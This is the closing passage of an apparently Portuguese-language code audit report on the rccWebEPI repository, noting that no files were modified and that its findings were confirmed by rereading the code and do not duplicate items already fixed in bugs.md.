- Nenhum arquivo do repositório foi modificado (`git status` limpo no commit `8b45ae8`).

---

*Auditoria executada em 18/12/2026 sobre o commit `8b45ae8` de https://github.com/xcoelho/rccWebEPI.
Achados confirmados por re-leitura do código; nenhum duplica os itens já marcados como
RESOLVIDO/CORRIGIDO em `bugs.md`.*
